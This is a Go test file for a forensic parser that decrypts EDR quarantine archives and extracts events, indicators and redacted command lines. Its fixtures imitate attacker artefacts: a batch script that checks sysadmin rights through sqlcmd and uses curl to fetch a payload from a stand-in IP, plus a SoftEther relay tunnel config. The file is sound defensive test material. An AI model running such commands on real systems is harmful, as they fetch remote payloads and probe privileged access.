package falconnest

import (
	"archive/zip"
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"encoding/base64"
	"encoding/binary"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
	"unicode/utf16"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func encryptTestZip(t *testing.T, plain []byte, key []byte) []byte {
	t.Helper()
	iv := make([]byte, aes.BlockSize)
	if _, err := rand.Read(iv); err != nil {
		t.Fatal(err)
	}
	padLen := aes.BlockSize - (len(plain) % aes.BlockSize)
	padded := append(append([]byte{}, plain...), bytes.Repeat([]byte{byte(padLen)}, padLen)...)

	blk, err := aes.NewCipher(key)
	if err != nil {
		t.Fatal(err)
	}
	ct := make([]byte, len(padded))
	cipher.NewCBCEncrypter(blk, iv).CryptBlocks(ct, padded)

	var out bytes.Buffer
	_ = binary.Write(&out, binary.LittleEndian, uint32(len(iv)))
	out.Write(iv)
	out.Write(ct)
	return out.Bytes()
}

func buildZip(t *testing.T, files map[string][]byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for name, content := range files {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := w.Write(content); err != nil {
			t.Fatal(err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func encodeUTF16LEBOM(s string) []byte {
	u := utf16.Encode([]rune(s))
	out := make([]byte, 2+len(u)*2)
	out[0], out[1] = 0xFF, 0xFE
	for i, c := range u {
		binary.LittleEndian.PutUint16(out[2+i*2:], c)
	}
	return out
}

func TestDetect(t *testing.T) {
	p := New()
	for _, ok := range []string{
		`ProgramData\FalconComplete\case-001.zip.AES`,
		`C/Windows/Temp/falconcomplete/quarantine.zip.aes`,
		`FalconComplete/fcnest.json`,
		`fcnest.json`,
	} {
		if !p.Detect(ok) {
			t.Errorf("Detect(%q) = false, want true", ok)
		}
	}
	for _, no := range []string{
		`Users/admin/archive.zip.aes`,
		`FalconComplete/notes.txt`,
		`manifest.json`,
	} {
		if p.Detect(no) {
			t.Errorf("Detect(%q) = true, want false", no)
		}
	}
}

func TestParseEncryptedArchiveFullPipeline(t *testing.T) {
	// Synthetic 32-byte AES-256 test key (NOT a real client key).
	synthKey := bytes.Repeat([]byte("K"), 32)
	t.Setenv(keyEnvVar, base64.StdEncoding.EncodeToString(synthKey))

	manifestJSON := `[
  {
    "OriginalPath": "C:\\Windows\\Temp\\run.bat",
    "CreationTimeUTC": "4/1/2026 2:15:30 PM",
    "LastWriteTimeUTC": "4/1/2026 2:16:00 PM",
    "SHA256": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
    "StoredName": "run.bat"
  }
]`
	softetherCfg := `# Software Configuration File
declare root
{
	declare VirtualHUB
	{
		declare DEFAULT
		{
			declare CascadeList
			{
				declare Cascade0
				{
					string Hostname 203.0.113.55
					string HubName RELAY
					uint Port 443
					string Username relay_user
				}
			}
		}
	}
}
`
	batScript := `@echo off
sqlcmd -S SRV-DB-01 -U sa -P SyntheticTestPass99! -Q "SELECT IS_SRVROLEMEMBER('sysadmin')"
curl -s http://198.51.100.10/payload.bin -o C:\Windows\Temp\p.bin
rem tunnel https://example-tunnel.lhr.life/cb ServerPassword=AnotherSecretValue42
`
	nestedZip := buildZip(t, map[string][]byte{
		"relay.cfg":   []byte(softetherCfg),
		"hamcore.se2": append([]byte("HamC"), make([]byte, 64)...),
	})
	outerZip := buildZip(t, map[string][]byte{
		"fcnest.json": encodeUTF16LEBOM(manifestJSON),
		"run.bat":     []byte(batScript),
		"tool.exe":    append([]byte{'M', 'Z', 0x90, 0x00}, make([]byte, 64)...),
		"nested.zip":  nestedZip,
	})

	encBytes := encryptTestZip(t, outerZip, synthKey)
	fp := filepath.Join(t.TempDir(), "quarantine.zip.AES")
	if err := os.WriteFile(fp, encBytes, 0o600); err != nil {
		t.Fatal(err)
	}

	res, err := New().ParseWithContext(fp, parsers.ParseContext{
		EvidencePath: "ProgramData/FalconComplete/quarantine.zip.AES",
	})
	if err != nil {
		t.Fatalf("ParseWithContext error: %v", err)
	}

	var manifestEv, scriptEv, peEv, hamEv, seEv *model.Event
	for i := range res.Events {
		ev := &res.Events[i]
		switch ev.EventType {
		case model.EventEDRQuarantineManifest:
			manifestEv = ev
		case model.EventEDRQuarantineScriptIOC:
			scriptEv = ev
		case model.EventEDRQuarantineBinary:
			if ev.Extra["binary_format"] == "pe" {
				peEv = ev
			} else if ev.Extra["binary_format"] == "softether_hamcore" {
				hamEv = ev
			}
		case model.EventSoftEtherCascadeConfig:
			seEv = ev
		}
	}

	if manifestEv == nil {
		t.Fatal("missing edr_quarantine_manifest event")
	}
	if manifestEv.FilePath != `C:\Windows\Temp\run.bat` {
		t.Errorf("manifest FilePath = %q", manifestEv.FilePath)
	}
	wantTS := time.Date(2026, 4, 1, 14, 15, 30, 0, time.UTC)
	if !manifestEv.Timestamp.Equal(wantTS) {
		t.Errorf("manifest Timestamp = %v, want %v", manifestEv.Timestamp, wantTS)
	}
	if manifestEv.Extra["sha256"] != strings.Repeat("a", 64) || manifestEv.Extra["stored_name"] != "run.bat" {
		t.Errorf("manifest Extra = %+v", manifestEv.Extra)
	}

	if scriptEv == nil {
		t.Fatal("missing edr_quarantine_script_ioc event")
	}
	if strings.Contains(scriptEv.CommandLine, "SyntheticTestPass99!") || strings.Contains(scriptEv.CommandLine, "AnotherSecretValue42") {
		t.Errorf("password leaked in CommandLine: %q", scriptEv.CommandLine)
	}
	if !strings.Contains(scriptEv.CommandLine, "[REDACTED]") {
		t.Errorf("expected [REDACTED] in CommandLine: %q", scriptEv.CommandLine)
	}
	if scriptEv.NetworkDest == "" || !strings.Contains(scriptEv.Extra["extracted_ips"], "198.51.100.10") || !strings.Contains(scriptEv.Extra["extracted_urls"], "example-tunnel.lhr.life") {
		t.Errorf("missing extracted IOCs: dest=%q extra=%+v", scriptEv.NetworkDest, scriptEv.Extra)
	}

	if peEv == nil || hamEv == nil {
		t.Fatalf("expected both PE and SoftEther HamCore binary events, got pe=%v ham=%v", peEv != nil, hamEv != nil)
	}

	if seEv == nil {
		t.Fatal("missing softether_cascade_config event from nested .cfg")
	}
	if seEv.NetworkDest != "203.0.113.55" || seEv.NetworkDestPort != 443 || seEv.Extra["quarantine_archive"] != "ProgramData/FalconComplete/quarantine.zip.AES" {
		t.Errorf("unexpected SoftEther event: %+v", seEv)
	}
}

func TestParseEncryptedArchiveKeyMismatch(t *testing.T) {
	// Encrypt with synthetic key A, configure env with synthetic key B -> clean observation event.
	keyA := bytes.Repeat([]byte("A"), 32)
	keyB := bytes.Repeat([]byte("B"), 32)
	t.Setenv(keyEnvVar, base64.StdEncoding.EncodeToString(keyB))

	zipData := buildZip(t, map[string][]byte{"hello.txt": []byte("hello")})
	enc := encryptTestZip(t, zipData, keyA)
	fp := filepath.Join(t.TempDir(), "locked.zip.aes")
	if err := os.WriteFile(fp, enc, 0o600); err != nil {
		t.Fatal(err)
	}

	res, err := New().ParseWithContext(fp, parsers.ParseContext{EvidencePath: "FalconComplete/locked.zip.aes"})
	if err != nil {
		t.Fatalf("wrong key must not crash parser, got err: %v", err)
	}
	if len(res.Events) != 1 || res.Events[0].EventType != model.EventEDRQuarantineEncrypted || res.Events[0].Extra["decryption_status"] != "key_mismatch" {
		t.Fatalf("unexpected events on key mismatch: %+v", res.Events)
	}
}

func TestParseStandaloneUTF8Manifest(t *testing.T) {
	body := `{"OriginalPath":"C:\\Users\\Public\\note.ps1","CreationTimeUTC":"2026-04-02T08:30:00Z","LastWriteTimeUTC":"2026-04-02T08:31:00Z","SHA256":"bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb","StoredName":"note.ps1"}`
	fp := filepath.Join(t.TempDir(), "fcnest.json")
	if err := os.WriteFile(fp, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}
	res, err := New().ParseWithContext(fp, parsers.ParseContext{EvidencePath: "FalconComplete/fcnest.json"})
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Events) != 1 || res.Events[0].EventType != model.EventEDRQuarantineManifest {
		t.Fatalf("unexpected standalone manifest result: %+v", res.Events)
	}
	if !res.Events[0].Timestamp.Equal(time.Date(2026, 4, 2, 8, 30, 0, 0, time.UTC)) {
		t.Errorf("unexpected ts: %v", res.Events[0].Timestamp)
	}
}
